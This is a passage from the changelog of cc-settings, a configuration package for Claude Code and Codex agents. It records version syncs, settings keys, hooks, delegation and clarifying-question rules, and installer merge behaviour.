- **Denied-command handoff** (`CLAUDE-FULL.md` Autonomy, Codex adapter): a denied command is never retried, split, or rephrased. It goes into `~/.claude/tmp/handoff-<session>.sh`, the user gets one `! bash <path>` line, and work continues on what does not depend on it. Long runs enumerate their privileged commands into that script up front.
- **Stop-loss on environment blockers** (`AGENTS.md`, `/fix`): an OS, device, vendor, or network blocker gets about 20 minutes or 30 tool calls, then a written diagnosis (ruled out with evidence, likely cause, ranked next options) instead of another attempt.
- **Shell commands** (`AGENTS.md`): quote globs and paths, absolute paths over `cd` chains, one destructive step per command so a denial or failure stops exactly one thing.
- **Swarm git ownership** (`/orchestrate`, `maestro`): the lead owns every git operation; subagents never commit, stash, or switch branches.
- **`/ship` checks for an existing PR** on the branch before `gh pr create`.
- The clarifying round names which repository, host, machine, or branch a request targets when more than one is in play.

**Files changed:**
- AGENTS.md, CLAUDE-FULL.md, codex/AGENTS.append.md, agents/maestro.md
- skills/fix/SKILL.md, skills/orchestrate/SKILL.md, skills/ship/SKILL.md
- src/setup.ts, package.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json
- CHANGELOG.md

## [15.18.0] — 2026-09-17

Non-trivial work now opens with one interactive round of clarifying questions. The guidance used to say "ask only for a decision the user owns", so the interactive question tool was reached for by three skills and rarely otherwise; answering a few concrete questions up front has proven the cheapest way to avoid a wrong build.

- New guardrail in `AGENTS.md`, "Clarify Before Full Work Mode": when a task crosses the delegation bar (3+ files, 12+ tool calls, security-sensitive code) or its readings diverge, ask up to 4 questions through the host's interactive tool, each with 2 to 4 options and the recommendation first, then start. One round; read before asking; ask only what the user alone knows.
- The Darkroom output style and `CLAUDE-FULL.md` carry the same rule for Claude Code (`AskUserQuestion`). The Codex adapter explains that `request_user_input` exists only in Plan mode, so a non-trivial task switches to Plan mode (`/plan`) for the round and back to Pair or Execute mode for the work.
- `/build` gains an ASK verdict between GO and NO-GO; `/fix` and `/refactor` open with a clarify step.
- The UserPromptSubmit breadth hook now adds the reminder to its nudge when a prompt crosses the threshold.

**Files changed:**
- AGENTS.md, CLAUDE-FULL.md, output-styles/darkroom.md, codex/AGENTS.append.md
- skills/build/SKILL.md, skills/fix/SKILL.md, skills/refactor/SKILL.md
- src/hooks/delegation-detector.ts, docs/system-overview.md
- src/setup.ts, package.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json
- CHANGELOG.md

## [15.17.1] — 2026-09-17

Docs only. The README's "What cc-settings adds" section now compares a vanilla Claude Code or Codex install with a cc-settings install request by request ("fix this bug", "ship it", a force-push, a `drizzle-kit push`), then lists the pieces with their counts: standards, 38 skills, 10 role agents, 36 hooks on 18 events, model routing, 4 MCP servers, team knowledge, ownership and rollback. `docs/system-overview.md` gains a short "Compared with a vanilla install" section that points at it.

**Files changed:**
- README.md, docs/system-overview.md
- src/setup.ts, package.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json
- CHANGELOG.md

## [15.17.0] — 2026-09-17

team-knowledge was write-only in practice: `/share-learning` posted notes, but an agent only ever saw a note count at session start and never a title. This release adds a read path and folds the generic notes into the rules and profiles that load anyway.

- The index cache (`~/.claude/tmp/knowledge-index.json`, 6h TTL) now stores kind, hook line, and tags per note, parsed from the corpus INDEX.md. The corpus's index builder emits tags on every line (`- [kind: name](name.md) — hook · tags: a, b`); that format is the contract, documented in `docs/knowledge-system.md`.
- New PreToolUse hook `knowledge-hint.ts` (matcher `Bash|Edit|Write`) surfaces up to 3 notes whose tags or slug words match the command or edited file, once per note per session, via the `additionalContext` envelope. Scoring: a curated tag scores 3, a slug-only word 2, a generic word 1, threshold 3; state lives in `~/.claude/tmp/knowledge-hints.json`, pruned to 30 sessions. Cache-only, never the network, fail-open.
- The SessionStart banner now gives the `gh api` read command. `/fix`, `/lighthouse`, `/build`, and `/ship` gain a one-line, fail-open "check the index" step at the point a gotcha would bite.
- Folded into cc-settings: frame-loop rules (no layout reads in per-frame callbacks, quantized custom-property writes) in `rules/react-perf.md`; "History Belongs in Git, Not in Code" in `AGENTS.md`; `cacheComponents` guidance in `profiles/nextjs.md`; GPU resource ownership and the software-renderer mount gate in `profiles/webgl.md`; the post-dev-server `AGENTS.md` diff check in `rules/git.md`.
- Corpus cleanup on `darkroomengineering/team-knowledge`: four obsolete cc-settings and board-era notes removed, two rewritten to current behaviour, seven folded notes point at their cc-settings copy. This repo's CLAUDE.md now requires rewriting or deleting a note in the same push that closes the bug it documents.
- Claude managed-files manifest v10 and Codex runtime manifest v8 carry the two new source files; earlier versions stay frozen.

**Files changed:**
- src/hooks/knowledge-hint.ts, src/lib/knowledge-hint.ts, tests/knowledge-hint.test.ts (new)
- src/lib/knowledge-index.ts, src/lib/team-knowledge.ts, tests/knowledge-index.test.ts, tests/team-knowledge.test.ts
- config/40-hooks.json
- src/lib/claude-managed-file-manifests.ts, src/lib/codex-runtime-manifests.ts, src/lib/install-source-inventory.ts
- rules/react-perf.md, rules/git.md, profiles/nextjs.md, profiles/webgl.md, AGENTS.md
- skills/fix/SKILL.md, skills/lighthouse/SKILL.md, skills/build/SKILL.md, skills/ship/SKILL.md
- docs/knowledge-system.md, docs/hooks-reference.md, docs/settings-reference.md, CLAUDE.md
- src/setup.ts, package.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json
- CHANGELOG.md

## [15.16.0] — 2026-09-16

`/cc sync` now tracks the Codex CLI as a second upstream, since Codex is a first-class install target.

- New `upstream/codex-manifest.json` records the latest stable `@openai/codex` version the repo was triaged against (baseline 0.154.0), the Codex surfaces the installer writes or reads (`agents/*.toml` fields, `rules/darkroom.rules`, the plugin manifest and hooks, the `config.toml` keys `codex:skill-budget` and `migrate:codex-skills` read), and per-window notes. The surfaces list is reference-only: there is no zod schema for Codex config, so the scanner cannot diff it.
- `bun run upstream:scan` fetches both npm packages and reports drift per upstream. CI keeps running it.
- `/cc sync` gains a Codex track: release notes come from `gh release view rust-v<X> -R openai/codex` per stable tag (alpha and Python SDK tags are ignored), a Codex cross-reference table points at the installer files, and Phase 6 bumps both manifests. When only one upstream drifts, the skill runs the remaining phases for that one.
- `tests/plugin-manifest.test.ts` checks both manifests parse with semver versions and that the skill documents both.

**Files changed:**
- upstream/codex-manifest.json (new)
- src/upstream/scan.ts
- skills/cc/SKILL.md
- tests/plugin-manifest.test.ts
- docs/codex.md, CLAUDE.md
- src/setup.ts, package.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json
- CHANGELOG.md

## [15.15.0] — 2026-09-16

Sync with Claude Code v2.1.273 (from v2.1.270; 2.1.272 was bug fixes only).

**Adopted:**
- `omitClaudeMd` agent frontmatter (v2.1.271) — optional boolean in `src/schemas/agent.ts`, documented in `docs/frontmatter-reference.md` and the subagent-context note in `CLAUDE-FULL.md`. A subagent with it runs without user, project, and local CLAUDE.md while managed policy files still load. No cc-settings agent sets it, because AGENTS.md standards reach subagents through the CLAUDE.md hierarchy; the doc says to restate critical rules in such an agent's prompt.
- Three env vars tracked in the manifest and `docs/settings-reference.md`: `CLAUDE_CODE_GATEWAY_HINT_HEADERS` (v2.1.273, opt-in gateway hint request headers), `CLAUDE_CODE_AUTO_MODE_SERVER` (v2.1.273, server-side auto-mode classifier on Bedrock, Vertex and Foundry now that local is the default), and `CLAUDE_CODE_SKIP_FAST_MODE_ORG_CHECK` (pre-existing; v2.1.271 makes an API fast-mode rejection stand for the session).
- `modelPricing.multiplier` may exceed 1, up to 10, for marked-up internal chargeback (v2.1.271). Schema already loose; docs updated.

**Docs-only:**
- Dynamic workflow medium guideline is under 10 agents, down from 15, and Pro plans default to small (v2.1.271): `skills/orchestrate/SKILL.md`, `skills/audit/SKILL.md`, `workflowSizeGuideline` row.
- Auto mode: inline `!` shell commands in skills follow default-mode permission rules, subagent hand-back is classifier-reviewed, and Monitor watches always carry a deadline with the `persistent` option removed (v2.1.271).
- `SendMessage` to a session that holds the message for approval now leaves a delivery notice (v2.1.271).
- `permissions.blockReadsOutsideWorkingDirectories` also keeps a repo-chosen memory directory out of the prompt (v2.1.273).
- `OTEL_LOG_TOOL_DETAILS` adds real agent, skill, plugin and MCP server names to cost metrics (v2.1.273).

**Deletions / Native-now-redundant:** none. The Bash permission-checker fixes and the 2.1.268 revert do not overlap `permissions-check.ts`.

**Fix:** `AGENTS.md` had been over its 16 KiB always-loaded ceiling since v15.14.1 added the Swift animation bullet, failing `tests/plugin-manifest.test.ts`. Tightened that bullet and six other paragraphs without dropping a rule; the file is now 3 bytes under.

**Files changed:**
- src/schemas/agent.ts
- upstream/claude-code-manifest.json
- docs/frontmatter-reference.md
- docs/settings-reference.md
- CLAUDE-FULL.md
- skills/orchestrate/SKILL.md
- skills/audit/SKILL.md
- AGENTS.md
- src/setup.ts, package.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json
- CHANGELOG.md

## [15.14.2] — 2026-09-16

- `codex:skill-budget` estimated listing overhead at 48 characters per skill; a live Codex run
  showed 12 descriptions still trimmed while the report said "under budget". Back-solved from
  Codex's own `budget_limit` line, the overhead is about 57 characters per entry, so the
  estimator now uses 64 and an under-budget verdict means Codex renders every description whole.

## [15.14.1] — 2026-09-16

- The Swift animation frame-rate bar now reaches Codex and every other AGENTS.md consumer: a
  short Performance bullet in `AGENTS.md` carries the rule's decisions and points at
  `rules/swift-animation.md` for the full text. Codex has no path-scoped rules, so this is the
  portable form.

## [15.14.0] — 2026-09-16

- Codex "skill descriptions were shortened" now has a measuring tool and correct guidance.
  `bun run codex:skill-budget` reads `config.toml`, walks every enabled plugin and user skill
  directory, and reports description characters per source against the budget, the longest
  descriptions (trimmed first), and which single plugin would cover the overshoot if disabled.
  It exits 1 when over and never edits `config.toml`. The docs previously told users to raise
  `[skills] max_context_tokens`; verified on codex-cli 0.154.0 that the key only lowers the 2%
  cap (10,000 tokens on `gpt-6-astra`), so `docs/codex.md`, `docs/troubleshooting.md`, and the
  `lint-skills` ceiling comment now say so. Claude manifest version 9, Codex runtime manifest
  version 7.
- New `rules/swift-animation.md`, loaded for `.swift` files: SwiftUI animations at the display's
  maximum frame rate, distilled from WWDC23 session 10156 "Explore SwiftUI animation" (built-in
  animatable modifiers over custom `Animatable`, springs that merge and keep velocity, scoped
  `.animation` modifiers against accidental animations) plus the ProMotion unlock keys from
  Apple's docs and an Instruments verification bar. `/audit motion` points Swift targets at it.
  Full profile only; light installs carry no rules.
- Default Claude Code to the classic renderer so terminal-native double-click selection and
  scrollback remain available. Stop forcing fullscreen with `CLAUDE_CODE_NO_FLICKER`; updates
  remove the old managed value when it still matches the installation baseline, while preserving
  explicit user renderer preferences. Correct the mouse-capture documentation.

## [15.13.0] — 2026-09-13

- Align delegation between hosts so a cc-settings user gets the same behavior in Claude Code
  and standalone Codex. Claude Code's delegation threshold drops from 20 to 12 tool calls,
  matching Codex (3+ files, 12+ tool calls, or security-sensitive code). The Codex adapter
  (`codex/AGENTS.append.md`) now carries the same routing table, the same MUST rows (tests,
  security, deslop, 3+ independent workstreams in parallel), the override-with-a-reason rule,
  the delegate-together-and-keep-working rule, resume-instead-of-respawn, and the implementer
  briefing contract, expressed in Codex's native `spawn_agent` / `send_message` /
  `followup_task` terms. Writers still share one working tree on Codex, so that difference
  stays documented rather than papered over.

## [15.12.0] — 2026-09-13

Synced with Claude Code v2.1.270 (from v2.1.266). 2.1.270 is a single permission regression fix; the substantive entries are in 2.1.267 through 2.1.269. Three settings keys adopted, six env vars tracked, no dedupe.

**Adopted:**
- `maxEffortLevel` (2.1.267) in `src/schemas/settings.ts`, the manifest, and `docs/settings-reference.md`: caps effort on every provider, top-level or per model under the new `modelSettings` container, which is modelled as a loose record so per-model keys survive parse. Matters because teams that pin `CLAUDE_CODE_EFFORT_LEVEL` now have a hard ceiling instead of a default.
- `bashEditDiffEnabled` (2.1.269), same three files: the Bash tool result carries a diff of the files the command changed. Documented, not enabled in `config/10-core.json`.
- `gatewayInternalNetworks` (2.1.268, managed), same three files: the org's own public IPv4 CIDRs allowed for gateway `/login`. Added for schema parity with the other managed keys.
- Six env vars in the manifest and the env table: `OTEL_METRICS_INCLUDE_REPOSITORY`, `CLAUDE_CODE_GATEWAY_MODEL_DISCOVERY_TIMEOUT_MS`, `CLAUDE_CODE_WORKFLOW_MAX_CONCURRENT_AGENTS`, `CLAUDE_CODE_BG_TASKS_REPORT_RUNNING`, `CLAUDE_CODE_RESUME_INTERRUPTED_TURN_MAX_AGE_MS` (2.1.269), `CLAUDE_CODE_WEBFETCH_DEADLINE_MS` (2.1.268). `skills/orchestrate/SKILL.md` now says the 16-agent workflow concurrency cap is raisable.
- Docs: `/output-style [name]` noted in `CLAUDE-FULL.md` (2.1.269); `effort:` frontmatter now honored on Fable 5 and Opus 4.7/4.8 in `docs/frontmatter-reference.md` (2.1.267); `rules/git.md` notes the native attribution reminder now yields to the no-attribution rule (2.1.269).

**Deletions / Native-now-redundant:** none. `claude plugin eval` scores plugin eval suites and does not overlap `/autoresearch`.

**Files changed:**
- src/schemas/settings.ts
- upstream/claude-code-manifest.json
- docs/settings-reference.md
- docs/frontmatter-reference.md
- skills/orchestrate/SKILL.md
- CLAUDE-FULL.md
- rules/git.md
- src/setup.ts
- package.json
- .claude-plugin/plugin.json
- .codex-plugin/plugin.json
- CHANGELOG.md

## [15.11.0] — 2026-09-12

- Route Codex calls by task shape: `codex exec` defaults to GPT-5.6 Sol, `codex review` and
  `codex ask` to GPT-6 Astra, with `--model` and `CODEX_EXEC_MODEL` / `CODEX_REVIEW_MODEL` /
  `CODEX_ASK_MODEL` overrides. The bridge refuses to run from inside a Codex session.
- Give every native Codex agent a `model` derived from its Claude tier: judgment roles on Astra,
  execution roles on Sol. One routing table now drives both products.
- Add the Codex-to-Claude reverse bridge: `claude-run.ts review` and `ask` call headless Claude
  Code (Opus 5 by default) read-only, refuse inside a Claude session, and report when the Codex
  sandbox has no network. A Codex-only `claude-verifier` agent wraps it. Both product manifests
  move to a new version to own the new files.

## [15.10.0] — 2026-09-12

- Narrow all 38 skill descriptions to the situations each skill handles, dropping topic-word
  triggers and most skip clauses, per OpenAI's GPT-6 Astra guidance on over-broad activation.
  Total description bytes drop from 8674 to 7408; the lint ceiling tightens to 7424.
- Soften the portable AGENTS.md stopping rules: after two failed attempts, continue with the best
  alternative unless the choice changes the user's direction; local checks are granted up front
  instead of nagged; stating a plan is no longer read as waiting for approval.

## [15.9.0] — 2026-09-12

- Adapt the Codex bridge to GPT-6 Astra, following OpenAI's guidance on skills and prompts for
  it. `codex exec` now wraps every task in a completion contract (run the repo's local checks,
  fix what the change broke, do not stop after a first implementation, leave the diff
  uncommitted, report what was verified). `codex review` states the diff and the review contract
  instead of scripting `git status` and `git diff` steps.
- Add persistence and boundary guidance to the standalone Codex adapter and to every native
  role agent: define done before starting, run local checks without asking at each step, and
  treat "ask first" language as covering destructive or irreversible actions only.
- Document how to write tasks and `AGENTS.md` instructions for GPT-6 Astra in the Codex docs
  and the `/codex` skill.

## [15.8.1] — 2026-09-11

- Preserve personal settings across reinstalls by recording team contributions separately from
  merged snapshots. Serialize installer lock transitions and refresh isolated Git indexes so
  auto-update recognizes clean checkouts.
- Capture binary checkpoint changes and validate restore material before resetting files.
  Isolate freeze boundaries by session, normalize removal targets, redact quoted and escaped
  credential assignments, and require generated ownership stamps before replacing project instructions.
- Resolve renamed imports and generic method references in codemap caller queries; discover
  `.mjs` and `.cjs` sources without a tsconfig and include them in change impact.
- Split installer responsibilities into bounded modules, share the explicit current runtime
  inventory, and ship the audit performance resources in both product installations while
  preserving historical ownership manifests.
- Correct test-runner selection, optional build gates, SSR-safe hook guidance, animation cleanup,
  JSON-LD escaping, and path-containment examples. Align runtime and installer documentation with
  the corrected behavior.

## [15.8.0] — 2026-09-09

Synced with Claude Code v2.1.266 (from v2.1.260). 2.1.262 and 2.1.264 have no changelog entry and 2.1.263 lists only "Bug fixes and reliability improvements"; the substantive entries are in 2.1.261 and 2.1.265. Two settings keys adopted, one key marked inert, one native command folded into the consolidate skill. This release also carries the unreleased cleanup below.

**Adopted:**
- `bashOutputMaxChars` and `taskOutputMaxChars` (upstream 2.1.261) in `src/schemas/settings.ts`, the manifest, and `docs/settings-reference.md`. Positive integers up to 128000 that raise how much Bash and background-task output reaches the model inline before the rest spills to a file. Not set in `config/10-core.json`; it is a per-user knob.
- `keybindingFlavor` is inert since upstream 2.1.261 (the prompt's word-editing keys always match Bash now). The schema keeps the key so files written for v2.1.238–v2.1.260 still parse; the docs say so.

**Native-now-redundant:**
- `/skill-doctor` (upstream 2.1.261) measures which loaded skills went unused and their context cost. The `consolidate` skill's "remove unused skills" step now points at it instead of guessing; `MANUAL.md` mentions it next to `/status` and `/hooks`. Nothing deleted.

**Skipped:** `--append-subagent-system-prompt-file`, `--plugin-dir` folder-of-plugins, the 1 GB tool-result cap (no config surface); `CLAUDE_CODE_USE_GATEWAY` regression and fix (env vars are reference-only, never set here); prompt-cache fixes for resumed subagents, teammates, and forked skills, the `/context` local estimate, the `rm -rf` prompt hardening, the auto-mode diagram-URL rule (behavior only); gateway, Bedrock, Vertex, Remote Control, Windows, VSCode, plugin-marketplace, and MCP SSE-fallback entries.

**Files changed:**
- `src/schemas/settings.ts`, `schemas/settings.schema.json`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `docs/settings-reference.md`
- `skills/consolidate/SKILL.md`
- `MANUAL.md`
- `src/setup.ts`, `package.json`, `.claude-plugin/plugin.json`, `.codex-plugin/plugin.json`
- `CHANGELOG.md`

**Cleanup (previously unreleased):**

Removed unused parallelmax and per-tool failure counters, unread skill markers, unused Node package-manager detection, and the always-success provenance stub. Tool cadence now runs only for Bash and Agent calls; review-queue and signature tracking remain. Removed conflicting editing/review instructions, false React batching advice, obsolete `defer` guidance, and overstated npm-installer guarantees.

Fixed three audit findings: the safety-net checks every removal operand, MCP reinstalls retain unknown user fields, and custom-path hook audits verify the selected installation's source manifest. Existing cleanup for retired state and checksum verification remain intact.

## [15.7.0] — 2026-09-04

Synced with Claude Code v2.1.260 (from v2.1.257). 2.1.258 was two fixes; 2.1.259 and 2.1.260 carried one managed settings key and one statusline payload extension for us. No dedupe this round.

**Adopted:**
- `managedMcpServers` (upstream 2.1.259) in `src/schemas/settings.ts`, the manifest, and `docs/settings-reference.md`. Org-delivered HTTP/SSE MCP servers as an object keyed by server name in the `.mcp.json` `mcpServers` shape; modelled with the shared `McpServers` record. The binary honors it only from managed settings and exempts it from `allowedMcpServers` / `deniedMcpServers`, which now govern user-added servers only.
- `prompt_cache.last_miss_cause` and `prompt_cache.miss_causes` (upstream 2.1.260) in `src/hooks/statusline.ts`. When the ♻ chip reads `cold`, it now appends the diagnosed cause, e.g. `♻42% cold ttl_expired_1h`, so a TTL expiry is distinguishable from a tools or system-prompt change the user triggered.

**Docs:**
- `docs/settings-reference.md`: `allowedMcpServers` scope narrowed to user-added servers (2.1.259); statusline note describes the cause suffix.
- `CLAUDE-FULL.md`: `/effort` on Fable 5.1 no longer invalidates the prompt cache mid-session (2.1.260).

**Skipped:** `--permission-prompts none`, `claude plugin validate --json`, `/diff`, `/reload-plugins` in headless, `/advisor` text form (no config surface); the `model: fable` `[1m]` fix; earlier 1M auto-compact and the removed one-hour subagent background limit (behavior only); GitLab (`pr.kind`, `glab mr`); gateway, Bedrock, VSCode, Remote Control, and remaining fixes.

**Files changed:**
- `src/schemas/settings.ts`, `schemas/settings.schema.json`
- `src/hooks/statusline.ts`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `docs/settings-reference.md`
- `CLAUDE-FULL.md`
- `CHANGELOG.md`, `package.json`, `.claude-plugin/plugin.json`, `.codex-plugin/plugin.json`, `src/setup.ts`

## [15.6.2] — 2026-09-04

`profiles/react-native.md` gains a "Release & TestFlight" section. The profile previously ended at `eas submit --platform ios`, which reaches only internal tester groups and says nothing about versioning; that gap produced a closed-version rejection and non-monotonic build numbers across five Expo apps on 2026-09-04.

- Freeze the marketing version during a beta and bump only the build number; only the first build per version string is reviewed, and a version that shipped to the App Store is closed for beta along with everything below it.
- `eas.json` uses `"appVersionSource": "remote"` with `autoIncrement: true` so build numbers stay monotonic.
- An EAS Workflow `testflight` job on `app_store_connect.build_upload` distributes every upload to the "Public Beta" external group with `submit_beta_review: true`; `eas submit --groups` cannot.
- Pre-implementation checklist gains a matching item. Shared copy lives in team-knowledge as `testflight-beta-versioning-and-eas-distribution`.

## [15.6.1] — 2026-09-02

Prompt audit against Claude Fable 5.1: removed instructions written for models that needed more pushing, and the hook text that repeated them every few tool calls.

- `output-styles/darkroom.md` no longer suppresses closing summaries or caps lists at five; it asks for a summary when a message has several outcomes and for lists that stay scannable. `rules/git.md` drops the five-bullet PR cap for the same reason.
- `CLAUDE-FULL.md` replaces the banned-phrase list in the Voice section with a positive description of the register; the no-em-dash house rule stays. Version-number parentheticals removed there and in `skills/orchestrate/SKILL.md`.
- `tool-cadence.ts` no longer injects the "Delegation check" reminder or the follow-up "Delegation violation" soft block; the streak counter still runs. The review-queue nudge is now one line with the count and the limit. `post-failure.ts` no longer injects "Tool X has failed N times"; `escalate-model.ts` already covers repeated failures by signature.
- `agents/planner.md` drops the "ALWAYS start by analyzing" booster; `agents/deslopper.md` drops the filled-in example report (the template stays); `skills/autoresearch/SKILL.md` replaces the STRENGTHEN mutation (which manufactured MUST/ALWAYS wording) with CLARIFY; `skills/tldr/SKILL.md` scopes the `language` rule to the opt-in llm-tldr engine, since the default engine detects the language itself.

## [15.5.0] — 2026-09-01

Synced with Claude Code v2.1.257 (from v2.1.247), moved the default session model to Claude Fable 5.1, and adapted the prompt surface to it. Of the ten upstream releases, 2.1.248, 2.1.251, 2.1.252, and 2.1.257 carried substance; the rest were "bug fixes and reliability improvements". No dedupe this round — nothing upstream subsumed a script we maintain.

**Adopted:**
- `PreModelSwitch` / `PostModelSwitch` hook events (upstream 2.1.251) in `src/schemas/hooks.ts` and the manifest, plus a new `src/hooks/model-switch-guard.ts` wired on `PreModelSwitch` with matcher `.*fable.*|.*mythos.*`: when the cached usage is ≥95% it answers `ask` with the pool numbers; at the critical band it answers `allow` with an annotation; otherwise it is silent. It never denies — the user owns the switch — and it does exactly one cached read because a timed-out PreModelSwitch hook blocks the switch (timeout pinned to 5s). Companion to the Fable 5.1 default below.
- Statusline `prompt_cache` payload (upstream 2.1.251): `src/hooks/statusline.ts` renders a ♻NN% cache-hit-ratio chip after the ⚡ quota chip (green ≥80%, yellow ≥50%, red below; `cold` when the prefix expired; hidden until three requests). `rate_limits.spend_limit` typed for gateway users, no visual yet.
- New settings keys accepted by the strict schema: `timeFormat`, `timeZone`, `permissions.blockReadsOutsideWorkingDirectories` (2.1.257), `desktopSessionCleanupPeriodDays` (2.1.248); agent frontmatter `experimental.cacheTtl` (2.1.248); env vars `CLAUDE_CODE_RESTRICTED`, `CLAUDE_CODE_SUBAGENT_MODEL_FORCE`, `SELF_HOSTED_RUNNER_CLIENT_LABEL` in the manifest and `docs/settings-reference.md`.
- Managed-file manifest version 5 → 6 so the new hook reaches existing installs; `emitHookSpecificOutput` helper in `src/lib/hook-runtime.ts` for hooks whose output carries a decision.
- Docs follow the 2.1.251 semantics change for `CLAUDE_CODE_SUBAGENT_MODEL` (now the default for every subagent, overridden by agent `model:` and per-spawn — built-in `Explore`/`Plan`/`general-purpose` now run on Sonnet), per-model `/effort` persistence, the `fable` alias moving to Fable 5.1, `defaultMode: "bypassPermissions"` being ignored in project settings, and project `env` no longer setting `CLAUDE_CONFIG_DIR`/`TMPDIR`.

**Deletions / Native-now-redundant:** none.

**Files changed:**
- src/schemas/hooks.ts, src/schemas/settings.ts, src/schemas/permissions.ts, src/schemas/agent.ts, schemas/*.schema.json
- upstream/claude-code-manifest.json
- src/hooks/model-switch-guard.ts (new), src/lib/hook-runtime.ts, config/40-hooks.json
- src/hooks/statusline.ts
- src/lib/claude-managed-file-manifests.ts
- tests/model-switch-guard.test.ts (new), tests/statusline-cache.test.ts (new), tests/install-e2e.test.ts
- docs/hooks-reference.md, docs/settings-reference.md, docs/frontmatter-reference.md, docs/agent-models.md, CLAUDE-FULL.md
- src/setup.ts, package.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json

Prompt surface adapted to Claude Fable 5.1 per Anthropic's [prompting guide](https://platform.claude.com/docs/en/build-with-claude/prompt-engineering/prompting-claude-fable-5-1). A scan of `CLAUDE-FULL.md`, the output style, rules, agents, and skills found none of the literal anti-patterns the guide flags (anti-formatting bans, "hold findings" lines, thinking suppression); the changes below are rules whose rationale shifted with the model.

**Adopted:**
- Editing rule now minimizes edit tokens: surgical `Edit` for any targeted change, `Write` only for new files or when most of a file changes, and one re-read-and-retry before falling back to `Write`. The old ">15 lines → Write" rule amplified 5.1's tendency to rewrite whole files.
- Register gains "no mannered prose" (5.1 prose runs denser) and a positive-framed formatting rule (5.1 under-formats, so bans would suppress needed structure) in both `CLAUDE-FULL.md` and `output-styles/darkroom.md`.
- Effort/context guidance is model-aware: on Fable 5.1, `medium` ≈ Fable 5 at lower cost, `low` answers from memory so raise it for lookups, and the 200K ceiling is about usage limits and attention rather than premium billing (1M at standard rates, cache reads 0.025x).
- Delegation: keep working while background agents run; the fast-moving-names verification rule generalizes the hardware/platform search rule to AI models and dev tools.
- `AGENTS.md` scopes committed tests to what the task asks for, sized like neighbors; scratch checks stay scratch.

**Files changed:**
- CLAUDE-FULL.md
- output-styles/darkroom.md
- AGENTS.md
- docs/agent-models.md

Default session model is now **Claude Fable 5.1** (`claude-fable-5-1`), replacing `claude-opus-5`. The whole team is on Max, where Fable has been included since 2026-07-20 (same weekly pool at ~2x the Opus 5 rate, capped at 50% of the weekly limit, extra-usage credits past that), so the default now buys 5.1's long-horizon agentic gains and the pool-burn trade-off is the team's stated preference. Judgment agents (`maestro`, `planner`, `security-reviewer`) stay pinned to `claude-opus-5`; `/model opus` remains the per-session step-down. Installs that never changed `model` move with the default through the v15.4.0 three-way merge; user-set models are untouched.

**Files changed:**
- config/10-core.json
- docs/agent-models.md
- docs/settings-reference.md

## [15.4.0] — 2026-08-27

Changed config defaults now reach existing installs: a value still equal to what the previous install wrote is treated as cc-settings' own old default and moved to the new team value, instead of user-wins freezing it forever. User-changed values keep winning everywhere.

**Adopted:**
- Three-way defaults update in the settings merge, driven by the recorded baseline (`baselineSettings` replaces v15.3.0's env-only `baselineEnv`): nested scalar conflicts in the default deep-merge strategy, `env` value conflicts, `permissions` scalar fields, and an uncustomized `statusLine` block (which now also picks up new sub-keys user-wins-whole silently dropped). Reported as "Updated N stale default(s) to the new team value".
- The block-level nested-ADD gap itself was already fixed in v12-era `bf9bfdd` (deep-merge lands team-only sub-keys); this closes the remaining CHANGED-default and dedicated-strategy cases.

**Files changed:**
- src/lib/settings-merge.ts
- src/setup.ts
- tests/settings-merge.test.ts
- package.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json
- CHANGELOG.md

## [15.3.0] — 2026-08-27

Env keys cc-settings retires between versions are now removed from existing installs automatically, instead of surviving until someone remembers the registry.

**Adopted:**
- Three-way env prune in the settings merge: the previous install's recorded baseline (`~/.claude/.cc-settings-baseline.json`, written since v13.1.0) is read before the managed footprint is cleaned and threaded into `mergeSettings` as `baselineEnv`. A key the old install wrote, the new config no longer sets, and the user never changed is pruned; a user-changed value survives as a user edit. First production caller of `readSettingsBaseline` — the first shipped slice of the three-way merge design, deliberately scoped to `env` only.
- `ENABLE_PROMPT_CACHING_1H` added to `DEPRECATED_ENV_KEYS` as the fallback for pre-v13.1.0 installs with no baseline (the v15.2.0 retirement that exposed this gap).

**Deletions / Native-now-redundant:**
- None. `DEPRECATED_ENV_KEYS` stays as the pre-baseline fallback path.

**Files changed:**
- src/setup.ts
- src/lib/settings-merge.ts
- src/lib/settings-baseline.ts
- tests/settings-merge.test.ts
- tests/install-e2e.test.ts
- package.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json
- CHANGELOG.md

## [15.2.0] — 2026-08-27

Claude Code v2.1.238 → v2.1.247 sync: six new settings keys typed, and the blanket 1-hour prompt-cache env var replaced by per-scope cache-TTL keys.

**Adopted:**
- `promptCacheTtl: "1h"` + `subagentPromptCacheTtl: "5m"` in `config/10-core.json` (upstream v2.1.242) — the main conversation keeps the 1-hour cache across breaks while subagents, workflows, and compaction drop back to 5 minutes, skipping the higher 1h cache-write rate on every fan-out.
- `feedbackDrafts` enum in the settings schema (v2.1.247) — SendFeedback draft control: notify / quiet / off.
- `spinnerTipsOverride` extended with `tips` entries (`{id, text, cooldownSessions, priority}` or plain strings), `tipsFile`, and `label` (v2.1.247).
- `modelPicker` (v2.1.242) — curated `/model` lineup with `options` rows and `replaceBuiltInOptions`.
- `keybindingFlavor` enum (v2.1.238) — `"readline"` Ctrl+W behavior.
- `modelPricing` loose object (v2.1.243, managed) — contracted per-model rates for `/cost` and telemetry.
- Manifest: five prompt-cache/feedback env vars added to `knownEnvVars` (reference-only).

**Deletions / Native-now-redundant:**
- `ENABLE_PROMPT_CACHING_1H` env removed from `config/10-core.json` — superseded by the typed `promptCacheTtl` / `subagentPromptCacheTtl` keys above (upstream v2.1.242); the settings keys sit above the env var in upstream precedence, so the var carried no remaining value.
- `docs/settings-reference.md` `effortLevel` prose said cc-settings pins `high`; the config pins `medium` — corrected.

**Files changed:**
- src/schemas/settings.ts
- schemas/settings.schema.json
- config/10-core.json
- upstream/claude-code-manifest.json
- docs/settings-reference.md
- src/setup.ts
- CHANGELOG.md

## [15.1.0] — 2026-08-27

- New `--fresh` install flag: reinstalls as if cc-settings were being added to
  a clean Claude Code setup for the first time. Removes
  `~/.claude/settings.json`, the prior-install sentinel
  (`.cc-settings-version`), the settings baseline
  (`.cc-settings-baseline.json`), and the hooks fingerprint
